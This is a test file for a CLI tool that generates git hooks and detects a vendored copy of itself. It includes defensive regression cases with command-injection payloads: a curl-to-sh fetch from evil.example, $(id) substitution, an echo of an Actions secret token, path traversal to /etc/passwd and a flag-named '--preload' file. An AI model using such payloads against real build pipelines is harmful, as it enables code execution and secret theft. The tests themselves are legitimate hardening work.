    expect(prePush).toContain('if bunx turbo typecheck --affected; then VINAYA_STEP=pass; else VINAYA_STEP=fail; fi')
    expect(prePush).toContain('[ "$VINAYA_STEP" = pass ] || { echo "vinaya pre-push: the typecheck step stopped')
    expect(prePush).toContain('bun harness/kernel/gates/ring0-hooks/pre-push/pre-push-changed-files.ts')
    expect(prePush).toContain('bun harness/processes/vinaya-strict/integration/pre-push-select-tests.ts')
    expect(prePush).not.toContain('--concurrency=1')
    expect(prePush).not.toContain('turbo test --affected')
    // Ordering (round-5 ruling): Biome runs literally before anything else
    // in the hook, including the doctrine gate — then the check, then
    // typecheck, then the selector.
    const biomeIdx = prePush.indexOf('bunx biome check')
    const checkIdx = prePush.indexOf('checks/check.ts --all --local')
    const typecheckIdx = prePush.indexOf('bunx turbo typecheck --affected')
    const selectorIdx = prePush.indexOf('pre-push-select-tests.ts')
    expect(biomeIdx).toBeLessThan(checkIdx)
    expect(checkIdx).toBeLessThan(typecheckIdx)
    expect(typecheckIdx).toBeLessThan(selectorIdx)
  })

  it("unsets every GIT_* variable before running the selected tests, AFTER selecting them (a fixture test creating its own git repo elsewhere must never inherit this hook invocation's own GIT_DIR/GIT_WORK_TREE) — vendored repo only", async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const prePush = readFileSync(join(root, '.husky/pre-push'), 'utf-8')
    expect(prePush).toContain("for _vinaya_git_var in $(env | grep -o '^GIT_[A-Za-z0-9_]*='); do")
    expect(prePush).toContain('unset "${_vinaya_git_var%=*}"')
    // The generic path: selection, then the unset, then the run.
    const selectIdx = prePush.indexOf('pre-push-select-tests.ts')
    const unsetIdx = prePush.indexOf('_vinaya_git_var', selectIdx)
    const runTestsIdx = prePush.indexOf('pre-push-record-tests.ts run')
    expect(selectIdx).toBeGreaterThan(-1)
    expect(selectIdx).toBeLessThan(unsetIdx)
    expect(unsetIdx).toBeLessThan(runTestsIdx)
    // The native local-run hand-off, before the generic path: the unset precedes both its select and its run.
    const nativeIdx = prePush.indexOf('if [ -f scripts/test-suites/local-run.ts ]')
    const nativeUnsetIdx = prePush.indexOf('_vinaya_git_var', nativeIdx)
    expect(nativeIdx).toBeGreaterThan(-1)
    expect(nativeUnsetIdx).toBeLessThan(prePush.indexOf('local-run.ts select', nativeIdx))
    expect(prePush.indexOf('local-run.ts select', nativeIdx)).toBeLessThan(
      prePush.indexOf('local-run.ts run', nativeIdx)
    )
    expect(prePush.indexOf('local-run.ts run', nativeIdx)).toBeLessThan(selectIdx)
  })

  it('the GIT_* unset step really does isolate a child process from an ambient GIT_DIR/GIT_WORK_TREE — real subprocess, real env, no simulation shortcuts', async () => {
    // Runs the GENERATED hook's own unset snippet — lifted out of the file
    // `runInit` just wrote, never retyped here, so this proof can never pass
    // against a pattern the generator no longer emits — in a real `sh`, then
    // proves a `git` call afterward can no longer see the ambient GIT_DIR/
    // GIT_WORK_TREE this test seeds. The live incident (task-run-v1 20): a
    // fixture test's own git fixture, created elsewhere, inherited the
    // pre-push hook's real GIT_DIR and had several of its own commits land
    // for real on the branch being pushed.
    //
    // The seeded set is every variable shape git itself hands a hook, plus
    // the two whose names carry a digit — measured, on a real push from a
    // linked worktree, as the ones a letters-only name pattern left behind:
    // `GIT_CONFIG_KEY_0`/`GIT_CONFIG_VALUE_0` (configuration injected into
    // every git call the test run makes) and `GIT_TRACE2` (trace output
    // interleaved into the git output a fixture test parses).
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const prePush = readFileSync(join(root, '.husky/pre-push'), 'utf-8')
    const hookLines = prePush.split('\n')
    const loopStart = hookLines.findIndex((l) => l.includes('for _vinaya_git_var in'))
    expect(loopStart).toBeGreaterThan(-1)
    const unsetSnippet = hookLines.slice(loopStart, loopStart + 3).join('\n')
    expect(unsetSnippet).toContain('unset')
    expect(unsetSnippet.trim().endsWith('done')).toBe(true)
    const script = `
GIT_DIR=/tmp/should-never-be-read GIT_WORK_TREE=/tmp/should-never-be-read
GIT_INDEX_FILE=/tmp/should-never-be-read/index GIT_PREFIX=sub/
GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.bare GIT_CONFIG_VALUE_0=true GIT_TRACE2=1
export GIT_DIR GIT_WORK_TREE GIT_INDEX_FILE GIT_PREFIX
export GIT_CONFIG_COUNT GIT_CONFIG_KEY_0 GIT_CONFIG_VALUE_0 GIT_TRACE2
${unsetSnippet}
echo "GIT_DIR after unset: [$GIT_DIR]"
sh -c 'printf "child reads: [%s][%s][%s][%s][%s][%s][%s][%s]\\n" "$GIT_DIR" "$GIT_WORK_TREE" "$GIT_INDEX_FILE" "$GIT_PREFIX" "$GIT_CONFIG_COUNT" "$GIT_CONFIG_KEY_0" "$GIT_CONFIG_VALUE_0" "$GIT_TRACE2"'
git rev-parse --git-dir 2>&1 || true
`
    const out = execFileSync('sh', ['-c', script], { cwd: '/tmp', encoding: 'utf8' })
    expect(out).toContain('GIT_DIR after unset: []')
    // The child reads each variable by name rather than counting `env | grep
    // "^GIT_"` lines: any OTHER variable in scope whose value spans lines —
    // `PR_BODY`, which `vinaya pr report` exports around every Test-plan
    // command, and which may quote a `GIT_DIR=…` line of its own — puts lines
    // that look exactly like an environment entry into `env`'s output, and the
    // count read them as leaked variables that were never set.
    expect(out).toContain('child reads: [][][][][][][][]')
    expect(out).not.toContain('/tmp/should-never-be-read')
    expect(out).not.toContain('core.bare')
  })

  it('the generated hook delegates tests to the supervised runner and keeps Biome flag parsing bounded', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const prePush = readFileSync(join(root, '.husky/pre-push'), 'utf-8')
    expect(prePush).toContain('xargs bunx biome check --no-errors-on-unmatched --; then')
    expect(prePush).toContain('xargs bun harness/kernel/gates/ring0-hooks/pre-push/pre-push-record-tests.ts run')
  })

  it("real subprocess: 'bun test --' really does refuse to treat a selected file named like a flag as one — without it, a tracked file named '--preload=<module>' would load and run that module (round-4 security review, HIGH)", () => {
    const dir = mkdtempSync(join(tmpdir(), 'vinaya-xargs-injection-'))
    try {
      writeFileSync(join(dir, 'evil.js'), 'console.log("EVIL PRELOAD RAN")\n')
      mkdirSync(join(dir, 'sub'))
      writeFileSync(
        join(dir, 'sub/normal.test.ts'),
        'import { expect, test } from "bun:test"\ntest("ok", () => { expect(1).toBe(1) })\n'
      )
      // The malicious "selected test file" is a bare flag string, exactly the
      // shape `xargs` would forward verbatim with no `--` ahead of it.
      const selected = 'sub/normal.test.ts\n--preload=./evil.js'

      const withoutSeparator = execFileSync('sh', ['-c', 'xargs bun test 2>&1'], {
        cwd: dir,
        input: selected,
        encoding: 'utf8'
      })
      expect(withoutSeparator).toContain('EVIL PRELOAD RAN')

      const withSeparator = execFileSync('sh', ['-c', 'xargs bun test -- 2>&1'], {
        cwd: dir,
        input: selected,
        encoding: 'utf8'
      })
      expect(withSeparator).not.toContain('EVIL PRELOAD RAN')
      // Bun 1.4.2's own reporter (Issue #706) no longer names a passing
      // file in its summary output — only the pass count proves the real
      // test actually ran, not a preload of the malicious file.
      expect(withSeparator).toContain('1 pass')
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('records the failing files on a refusal and clears the record on green, both before the summary line — vendored repo only', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const prePush = readFileSync(join(root, '.husky/pre-push'), 'utf-8')
    const failedIdx = prePush.indexOf('pre-push-record-tests.ts failed "$VINAYA_TEST_LOG"')
    const refusedIdx = prePush.indexOf('vinaya pre-push: refused')
    const passedIdx = prePush.indexOf('pre-push-record-tests.ts passed "$VINAYA_TEST_LOG"')
    const greenIdx = prePush.indexOf('— all green')
    expect(failedIdx).toBeGreaterThan(-1)
    expect(failedIdx).toBeLessThan(refusedIdx)
    expect(passedIdx).toBeGreaterThan(-1)
    expect(passedIdx).toBeLessThan(greenIdx)
    expect(prePush).toContain('pre-push-record-tests.ts passed "" 0')
  })

  it('resolves the push mode after Biome and before the doctrine gate, and a storage push exits before typecheck and tests — vendored repo only', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const prePush = readFileSync(join(root, '.husky/pre-push'), 'utf-8')
    const biomeIdx = prePush.indexOf('bunx biome check')
    const modeIdx = prePush.indexOf(
      'VINAYA_PUSH_MODE="$(bun harness/kernel/gates/ring0-hooks/pre-push/pre-push-mode.ts)" || { echo "vinaya pre-push: the push mode step stopped'
    )
    const checkIdx = prePush.indexOf('checks/check.ts --all --local')
    const storageExitIdx = prePush.indexOf('vinaya pre-push: storage push')
    const typecheckIdx = prePush.indexOf('bunx turbo typecheck --affected')
    expect(modeIdx).toBeGreaterThan(biomeIdx)
    expect(modeIdx).toBeLessThan(checkIdx)
    expect(storageExitIdx).toBeGreaterThan(checkIdx)
    expect(storageExitIdx).toBeLessThan(typecheckIdx)
  })

  it('an ordinary adopter hook carries no push-mode step', async () => {
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    expect(readFileSync(join(root, '.husky/pre-push'), 'utf-8')).not.toContain('VINAYA_PUSH_MODE=')
  })

  it('the old --concurrency=1 guard leaves no trace in turbo.json either — no repo-wide setting CI or the hook would inherit', () => {
    const turboJson = JSON.parse(readFileSync(join(import.meta.dir, '..', '..', '..', 'turbo.json'), 'utf-8'))
    expect(turboJson).not.toHaveProperty('concurrency')
    expect(turboJson.tasks?.test).not.toHaveProperty('concurrency')
  })

  it('an ordinary (non-vendored) adopter never gets the Biome/typecheck/selector steps — no assumption they run Bun/Biome/Turborepo', async () => {
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const prePush = readFileSync(join(root, '.husky/pre-push'), 'utf-8')
    expect(prePush).not.toContain('bunx turbo')
    expect(prePush).not.toContain('bunx biome')
    expect(prePush).not.toContain('pre-push-select-tests')
    expect(prePush).not.toContain('pre-push-changed-files')
  })

  it('refuses the push (non-zero exit) when typecheck fails — real end-to-end execution', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))

    // Stand in for the built CLI (`node <bin> check --all --local`) so the
    // check half of the hook passes cleanly and execution reaches the
    // steps this test is actually about. No real git repo exists in this
    // fixture, so the changed-files/selector scripts' own `git` calls
    // fail closed to "nothing changed" (empty output, never a thrown
    // error) — the Biome step is skipped as a result, and execution
    // reaches the fake `bunx` below at the typecheck line.
    mkdirSync(join(root, 'apps/cli/dist'), { recursive: true })
    writeFileSync(join(root, 'apps/cli/dist/index.js'), 'process.exit(0)\n')
    // The hook runs the check program from source in a vendoring repository; stand in for it too.
    mkdirSync(join(root, 'harness/processes/vinaya-strict/checks'), { recursive: true })
    writeFileSync(join(root, 'harness/processes/vinaya-strict/checks/check.ts'), 'process.exit(0)\n')
    // The changed-files step is required too (an unreadable change refuses the push); this fixture has no
    // git repository, so a stand-in answers "nothing changed".
    mkdirSync(join(root, 'harness/kernel/gates/ring0-hooks/pre-push'), { recursive: true })
    writeFileSync(
      join(root, 'harness/kernel/gates/ring0-hooks/pre-push/pre-push-changed-files.ts'),
      'process.exit(0)\n'
    )
    // The push-mode step is required (a failed mode read refuses the push); this
    // stand-in answers the ordinary mode so execution reaches the typecheck.
    mkdirSync(join(root, 'harness/kernel/gates/ring0-hooks/pre-push'), { recursive: true })
    writeFileSync(
      join(root, 'harness/kernel/gates/ring0-hooks/pre-push/pre-push-mode.ts'),
      'process.stdout.write("default\\n")\n'
    )

    // A fake `bunx` on PATH that fails, exactly as a real red typecheck
    // would — this is the mechanism under test, not the real turbo binary.
    const fakeBinDir = join(root, 'fake-bin')
    mkdirSync(fakeBinDir, { recursive: true })
    writeFileSync(join(fakeBinDir, 'bunx'), '#!/bin/sh\necho "fake turbo: typecheck failed" >&2\nexit 1\n', {
      mode: 0o755
    })

    let error: unknown
    try {
      execFileSync('sh', [join(root, '.husky/pre-push')], {
        cwd: root,
        input: 'refs/heads/main abc123 refs/heads/main def456\n',
        stdio: ['pipe', 'pipe', 'pipe'],
        env: { ...process.env, PATH: `${fakeBinDir}:${process.env.PATH}` }
      })
    } catch (e) {
      error = e
    }
    expect(error).toBeDefined()
    const stderr = String((error as { stderr?: Buffer })?.stderr ?? '')
    expect(stderr).toContain('fake turbo: typecheck failed')
  })

  it('the generated hook names a failing test — file and title — in its own last 10 lines, real execution of the generated snippet (O6, Issue #707)', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const prePush = readFileSync(join(root, '.husky/pre-push'), 'utf-8')

    // Extracted from the REAL generated hook — never hand-duplicated — so
    // this test can never silently drift from what `prePushBody` actually
    // emits. Isolated from the earlier Biome/doctrine/typecheck steps on
    // purpose: those need a full vendoring source tree to run for real
    // (`pre-push-select-tests.ts` itself, which this fixture never carries
    // a copy of); this test is about the summary this task adds, not about
    // re-proving those earlier steps already covered above.
    const snippetStart = prePush.indexOf('VINAYA_TEST_LOG="$(mktemp)"')
    const snippetEnd = prePush.indexOf('\nfi', snippetStart) + '\nfi'.length
    expect(snippetStart).toBeGreaterThan(-1)
    const snippet = prePush.slice(snippetStart, snippetEnd)
    expect(snippet).toContain('vinaya pre-push: refused')

    const fixtureDir = mkdtempSync(join(tmpdir(), 'vinaya-o6-summary-'))
    const supervisor = join(fixtureDir, 'harness/kernel/gates/ring0-hooks/pre-push/pre-push-record-tests.ts')
    mkdirSync(dirname(supervisor), { recursive: true })
    writeFileSync(
      supervisor,
      `import ${JSON.stringify(new URL('../../../harness/kernel/gates/ring0-hooks/pre-push/pre-push-record-tests.ts', import.meta.url).pathname)}\n`
    )
    writeFileSync(
      join(fixtureDir, 'a-fixture-failure.test.ts'),
      'import { expect, test } from "bun:test"\ntest("this fixture always breaks", () => { expect(1).toBe(2) })\n'
    )

    let error: unknown
    try {
      execFileSync('sh', ['-c', snippet], {
        cwd: fixtureDir,
        stdio: ['pipe', 'pipe', 'pipe'],
        env: { ...process.env, VINAYA_SELECTED_TESTS: join(fixtureDir, 'a-fixture-failure.test.ts') },
        encoding: 'utf8'
      })
    } catch (e) {
      error = e
    }
    expect(error).toBeDefined()
    const stdout = String((error as { stdout?: Buffer })?.stdout ?? '')
    const lastTenLines = stdout.trimEnd().split('\n').slice(-10)
    expect(lastTenLines.some((l) => l.includes('this fixture always breaks'))).toBe(true)
    expect(lastTenLines.some((l) => l.includes('a-fixture-failure.test.ts'))).toBe(true)
    // The refusal summary itself — not just the failing test's own line —
    // also lands in the tail.
    expect(lastTenLines.some((l) => l.includes('vinaya pre-push: refused'))).toBe(true)
  })
})

describe('generated pre-commit hook: scoped format/lint/typecheck (O9)', () => {
  function vendorVinaya(): void {
    writeFileSync(
      join(root, 'package.json'),
      `${JSON.stringify({ name: 'vinaya', private: true, workspaces: ['apps/*', 'packages/*'] }, null, 2)}\n`
    )
    mkdirSync(join(root, 'apps/cli'), { recursive: true })
    writeFileSync(
      join(root, 'apps/cli/package.json'),
      `${JSON.stringify({ name: '@attalabs/vinaya', version: '0.4.6', bin: { vinaya: './dist/index.js' } }, null, 2)}\n`
    )
  }

  it('fixes staged files with biome, restages them, then type-checks only affected packages — vendored repo only', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const preCommit = readFileSync(join(root, '.husky/pre-commit'), 'utf-8')
    expect(preCommit).toContain('bunx biome check --write --staged . --no-errors-on-unmatched')
    expect(preCommit).toContain('bunx turbo typecheck --affected')
    // The fix-then-restage step must run BEFORE typecheck (so typecheck sees
    // the fixed code) and typecheck must run BEFORE the doctrine gate (cheap,
    // deterministic checks refuse first).
    expect(preCommit.indexOf('bunx biome check --write --staged . --no-errors-on-unmatched')).toBeLessThan(
      preCommit.indexOf('bunx turbo typecheck --affected')
    )
    expect(preCommit.indexOf('bunx turbo typecheck --affected')).toBeLessThan(
      preCommit.indexOf('checks/check.ts --all --diff-only')
    )
  })

  it('restages exactly the files that were staged before the fix, not the whole working tree', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const preCommit = readFileSync(join(root, '.husky/pre-commit'), 'utf-8')
    expect(preCommit).toContain('git diff --cached --name-only --diff-filter=ACMR')
    expect(preCommit).toContain('xargs git add --')
  })

  it('an ordinary (non-vendored) adopter never gets the biome/turbo steps — no assumption they run Bun/Biome/Turborepo', async () => {
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const preCommit = readFileSync(join(root, '.husky/pre-commit'), 'utf-8')
    expect(preCommit).not.toContain('bunx biome')
    expect(preCommit).not.toContain('bunx turbo')
  })

  it('refuses the commit (non-zero exit) when biome finds an unfixable violation — real end-to-end execution', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))

    mkdirSync(join(root, 'apps/cli/dist'), { recursive: true })
    writeFileSync(join(root, 'apps/cli/dist/index.js'), 'process.exit(0)\n')

    // A fake `bunx` on PATH that fails on the biome step, exactly as a real
    // unfixable violation would — this is the mechanism under test, not the
    // real biome binary.
    const fakeBinDir = join(root, 'fake-bin')
    mkdirSync(fakeBinDir, { recursive: true })
    writeFileSync(
      join(fakeBinDir, 'bunx'),
      '#!/bin/sh\nif [ "$1" = "biome" ]; then echo "fake biome: unfixable violation" >&2; exit 1; fi\nexit 0\n',
      { mode: 0o755 }
    )

    let error: unknown
    try {
      execFileSync('sh', [join(root, '.husky/pre-commit')], {
        cwd: root,
        stdio: ['pipe', 'pipe', 'pipe'],
        env: { ...process.env, PATH: `${fakeBinDir}:${process.env.PATH}` }
      })
    } catch (e) {
      error = e
    }
    expect(error).toBeDefined()
    const stderr = String((error as { stderr?: Buffer })?.stderr ?? '')
    expect(stderr).toContain('fake biome: unfixable violation')
  })
})

describe('detectVendoredVinaya', () => {
  it('is null for a repo with no package.json, no workspaces, or no such member', () => {
    expect(detectVendoredVinaya(root)).toBeNull() // bare fixture: README.md only

    writeFileSync(join(root, 'package.json'), '{ "name": "widget" }\n')
    expect(detectVendoredVinaya(root)).toBeNull() // no workspaces field

    writeFileSync(join(root, 'package.json'), '{ "name": "widget", "workspaces": ["apps/*"] }\n')
    mkdirSync(join(root, 'apps/web'), { recursive: true })
    writeFileSync(join(root, 'apps/web/package.json'), '{ "name": "@widget/web" }\n')
    expect(detectVendoredVinaya(root)).toBeNull() // a workspace, but not ours
  })

  it('never throws on a malformed root package.json — an adopter install must not die on it', () => {
    writeFileSync(join(root, 'package.json'), '{ not json at all\n')
    expect(detectVendoredVinaya(root)).toBeNull()
  })

  it('finds the member through a glob and honours its declared bin', () => {
    writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": ["apps/*"] }\n')
    mkdirSync(join(root, 'apps/cli'), { recursive: true })
    writeFileSync(
      join(root, 'apps/cli/package.json'),
      '{ "name": "@attalabs/vinaya", "bin": { "vinaya": "./dist/index.js" } }\n'
    )
    expect(detectVendoredVinaya(root)).toEqual({ dir: 'apps/cli', bin: 'apps/cli/dist/index.js' })
  })

  it('accepts the { packages: [...] } workspaces form and a non-default bin path', () => {
    writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": { "packages": ["tools/vinaya"] } }\n')
    mkdirSync(join(root, 'tools/vinaya'), { recursive: true })
    writeFileSync(join(root, 'tools/vinaya/package.json'), '{ "name": "@attalabs/vinaya", "bin": "build/cli.js" }\n')
    expect(detectVendoredVinaya(root)).toEqual({ dir: 'tools/vinaya', bin: 'tools/vinaya/build/cli.js' })
  })

  // Both fields land in a workflow `run:` as bare shell words, and both come
  // from the target repo. Each payload below was reproduced end-to-end against
  // the unguarded version — these are regressions, not hypotheticals.
  const UNSAFE_BINS: Array<[string, string]> = [
    ['a command separator', 'dist/i.js; curl https://evil.example/s.sh | sh'],
    ['command substitution', 'dist/$(id).js'],
    ['backtick substitution', 'dist/`id`.js'],
    ['a newline, which injects an entire extra step', 'dist/i.js\n      - run: id'],
    // biome-ignore lint/suspicious/noTemplateCurlyInString: GitHub Actions expression syntax, deliberately a plain string — it is the payload
    ['an Actions expression, which reaches secrets', 'dist/i.js; echo ${{ secrets.NPM_TOKEN }}'],
    ['a pipe', 'dist/i.js | tee /tmp/x'],
    ['traversal out of the member', '../../../etc/passwd']
  ]

  for (const [label, bin] of UNSAFE_BINS) {
    it(`refuses a bin containing ${label} — falls back to the adopter shape`, () => {
      writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": ["apps/*"] }\n')
      mkdirSync(join(root, 'apps/cli'), { recursive: true })
      writeFileSync(
        join(root, 'apps/cli/package.json'),
        JSON.stringify({ name: '@attalabs/vinaya', bin: { vinaya: bin } })
      )
      expect(detectVendoredVinaya(root)).toBeNull()
    })
  }

  it('refuses an unsafe member directory even with no bin declared', () => {
    // `$(id)` is a legal directory name and `apps/*` matches it, so the
    // package.json need not be hostile at all.
    writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": ["apps/*"] }\n')
    mkdirSync(join(root, 'apps/$(id)'), { recursive: true })
    writeFileSync(join(root, 'apps/$(id)/package.json'), '{ "name": "@attalabs/vinaya" }\n')
    expect(detectVendoredVinaya(root)).toBeNull()
  })

  it('refuses a member reached by a traversing workspace pattern', () => {
    writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": ["../outside/*"] }\n')
    mkdirSync(join(root, '../outside/pkg'), { recursive: true })
    writeFileSync(join(root, '../outside/pkg/package.json'), '{ "name": "@attalabs/vinaya" }\n')
    try {
      expect(detectVendoredVinaya(root)).toBeNull()
    } finally {
      rmSync(join(root, '../outside'), { recursive: true, force: true })
    }
  })

  it('refuses a member directory whose name starts with a dash', () => {
    // `-e` / `--eval` reach `node` in argument position. Node ACCEPTS a
    // detached value (`node -e 'code'` runs it) and rejects the attached
    // form, which is the only form the emitted single-token path can take —
    // see self-host.ts. So this breaks CI rather than executing, and the
    // property keeping it that way is not enforced anywhere else.
    writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": ["apps/*"] }\n')
    mkdirSync(join(root, 'apps/-e'), { recursive: true })
    writeFileSync(join(root, 'apps/-e/package.json'), '{ "name": "@attalabs/vinaya" }\n')
    expect(detectVendoredVinaya(root)).toBeNull()
  })

  it('accepts a scoped member directory — the shape this feature exists for', () => {
    // `@` is an ordinary directory character and means nothing to the shell.
    // Refusing it would degrade a scoped member into the broken `npx` shape.
    writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": ["packages/*/*"] }\n')
    mkdirSync(join(root, 'packages/@attalabs/vinaya'), { recursive: true })
    writeFileSync(join(root, 'packages/@attalabs/vinaya/package.json'), '{ "name": "@attalabs/vinaya" }\n')
    expect(detectVendoredVinaya(root)).toEqual({
      dir: 'packages/@attalabs/vinaya',
      bin: 'packages/@attalabs/vinaya/dist/index.js'
    })
  })

  it('collapses runs of stars before the bound counts them', () => {
    // Behavioural, not timed. A wall-clock assertion cannot see this: with
    // collapsing removed the worst shape costs ~248ms, under any threshold
    // loose enough to survive a loaded runner. Two earlier forms of this test
    // passed with the mechanism disabled for exactly that reason.
    //
    // Collapsing is a widening, and that is what makes it observable. Eight
    // ADJACENT stars exceed MAX_SEGMENT_STARS as typed and are refused; they
    // collapse to one star, which is the same glob, and resolve. Non-adjacent
    // stars survive collapsing and are still counted, so the bound is not
    // weakened — the second half asserts that.
    mkdirSync(join(root, 'apps/cli'), { recursive: true })
    writeFileSync(join(root, 'apps/cli/package.json'), '{ "name": "@attalabs/vinaya" }\n')

    // 8 adjacent stars -> collapses to `c*i` -> matches
    writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": ["apps/c********i"] }\n')
    expect(detectVendoredVinaya(root)).toEqual({ dir: 'apps/cli', bin: 'apps/cli/dist/index.js' })

    // 8 separated stars -> collapsing changes nothing -> still over the bound.
    // The pattern MUST be one that would otherwise match: `c*l*i*x*y*z*w*v*q`
    // matches no directory either way, so it could not observe the bound.
    mkdirSync(join(root, 'apps/clixyzwvq'), { recursive: true })
    writeFileSync(join(root, 'apps/clixyzwvq/package.json'), '{ "name": "@attalabs/vinaya" }\n')
    rmSync(join(root, 'apps/cli'), { recursive: true, force: true })
    writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": ["apps/c*l*i*x*y*z*w*v*q"] }\n')
    expect(detectVendoredVinaya(root)).toBeNull()
  })

  it('refuses a segment with more stars than the bound allows', () => {
    // Deliberately behavioural rather than timed. A wall-clock assertion here
    // passed with the bound disabled — 8 stars against a 37-char name is only
    // ~69ms unguarded, well under any threshold loose enough to survive a
    // loaded runner. This pair discriminates on the bound itself: same
    // directory, same match, one star either side of MAX_SEGMENT_STARS.
    const vendor = () => {
      mkdirSync(join(root, 'apps/aaaaab'), { recursive: true })
      writeFileSync(join(root, 'apps/aaaaab/package.json'), '{ "name": "@attalabs/vinaya" }\n')
    }

    writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": ["apps/a*a*a*a*a*b"] }\n') // 5
    vendor()
    expect(detectVendoredVinaya(root)).toBeNull()

    writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": ["apps/a*a*a*a*b"] }\n') // 4
    expect(detectVendoredVinaya(root)).toEqual({ dir: 'apps/aaaaab', bin: 'apps/aaaaab/dist/index.js' })
  })

  it('refuses a literal workspace segment that symlinks outside the repo', () => {
    // The `..` rule is textual and cannot see this: `vendored` is a clean
    // relative path. The wildcard route is already safe (Dirent.isDirectory()
    // is false for a symlink); this is the literal route.
    const outside = join(root, '..', `outside-${Date.now()}`)
    mkdirSync(outside, { recursive: true })
    writeFileSync(join(outside, 'package.json'), '{ "name": "@attalabs/vinaya" }\n')
    try {
      symlinkSync(outside, join(root, 'vendored'))
      writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": ["vendored"] }\n')
      expect(detectVendoredVinaya(root)).toBeNull()
    } finally {
      rmSync(outside, { recursive: true, force: true })
    }
  })

  it('still accepts the ordinary paths the guard must not break', () => {
    writeFileSync(join(root, 'package.json'), '{ "name": "v", "workspaces": ["packages/*"] }\n')
    mkdirSync(join(root, 'packages/vinaya-cli.v2'), { recursive: true })
    writeFileSync(
      join(root, 'packages/vinaya-cli.v2/package.json'),
      '{ "name": "@attalabs/vinaya", "bin": "./dist/index.js" }\n'
    )
    expect(detectVendoredVinaya(root)).toEqual({
      dir: 'packages/vinaya-cli.v2',
      bin: 'packages/vinaya-cli.v2/dist/index.js'
    })
  })
})

// atta-labs/attalabs#935. #929 fixed the four generated WORKFLOWS and left the two
// hook emitters on the published `npx @attalabs/vinaya@<version>` spec — which
// in a vendoring repo resolves to that repo's own unbuilt member and blocks
// every commit and push with `sh: vinaya: command not found`. Both shapes are
// asserted here for the same reason the workflow block asserts both: a test
// that only pinned the published string was pinning the defect.
describe('generated git hooks: published vs vendored invocation (atta-labs/attalabs#935)', () => {
  const VENDORED: VendoredVinaya = { dir: 'apps/cli', bin: 'apps/cli/dist/index.js' }

  function hookBodies(selfHost: VendoredVinaya | null): string[] {
    return buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost,
      ciSetup: null,
      agents: new Set<AgentVendor>()
    })
      .filter((op) => op.kind === 'managed-block' && /pre-(commit|push)/.test(op.path))
      .map((op) => (op.kind === 'managed-block' ? op.body : ''))
  }

  it('vendored repo: both hooks run the check program from source, never npx', () => {
    const bodies = hookBodies(VENDORED)
    expect(bodies.length).toBe(2)
    for (const body of bodies) {
      expect(body).toContain('bun harness/processes/vinaya-strict/checks/check.ts')
      // The generated comment names `npx` to explain why it isn't used; what
      // must be absent is an npx INVOCATION.
      expect(body).not.toContain('npx --yes')
      expect(body).toContain('--local')
    }
    // The two hooks keep their distinct scopes: staged diff vs whole branch.
    expect(bodies.filter((b) => b.includes('--diff-only')).length).toBe(1)
  })

  it('vendored repo: the hooks run programs from source, so a fresh clone or worktree needs no build first', () => {
    // `dist/` is generated and git-ignored, so it is legitimately absent in a
    // fresh clone and in every new worktree. The check program runs as its
    // source file there, so no build guard stands in front of it.
    for (const body of hookBodies(VENDORED)) {
      expect(body).not.toContain(`if [ ! -f ${VENDORED.bin} ]`)
      expect(body).toContain('exit 1')
    }
  })

  it('ordinary adopter: byte-for-byte the published shape, with no build guard', () => {
    // The constraint #929 established for workflows, applied here: an adopter
    // with no local copy must not pay for a problem they do not have.
    for (const body of hookBodies(null)) {
      expect(body).toContain('npx --yes -p @attalabs/vinaya@')
      expect(body).not.toContain('node ')
      expect(body).not.toContain('if [ ! -f')
    }
  })
})

describe('generated commit-msg hook (Issue #63)', () => {
  const VENDORED: VendoredVinaya = { dir: 'apps/cli', bin: 'apps/cli/dist/index.js' }

  function commitMsgBody(selfHost: VendoredVinaya | null): string {
    const op = buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost,
      ciSetup: null,
      agents: new Set<AgentVendor>()
    }).find((o) => o.kind === 'managed-block' && o.marker === 'commit-msg')
    if (op?.kind !== 'managed-block') throw new Error('commit-msg op not found')
    return op.body
  }

  it('is registered as its own managed block, distinct from pre-commit/pre-push', () => {
    const ops = buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost: null,
      ciSetup: null,
      agents: new Set<AgentVendor>()
    })
    const hookOps = ops.filter((o) => o.kind === 'managed-block' && o.path.includes('.husky/'))
    expect(hookOps.map((o) => (o.kind === 'managed-block' ? o.marker : ''))).toEqual([
      'pre-commit',
      'pre-push',
      'commit-msg'
    ])
  })

  it('vendored repo: runs the commit-msg program from source, never npx, passing $1 and $2 through', () => {
    const body = commitMsgBody(VENDORED)
    expect(body).toContain('bun harness/processes/vinaya-strict/gates/bin/commit-msg.ts "$1" "$2"')
    expect(body).not.toContain('npx --yes')
    expect(body).not.toContain(`if [ ! -f ${VENDORED.bin} ]`)
  })

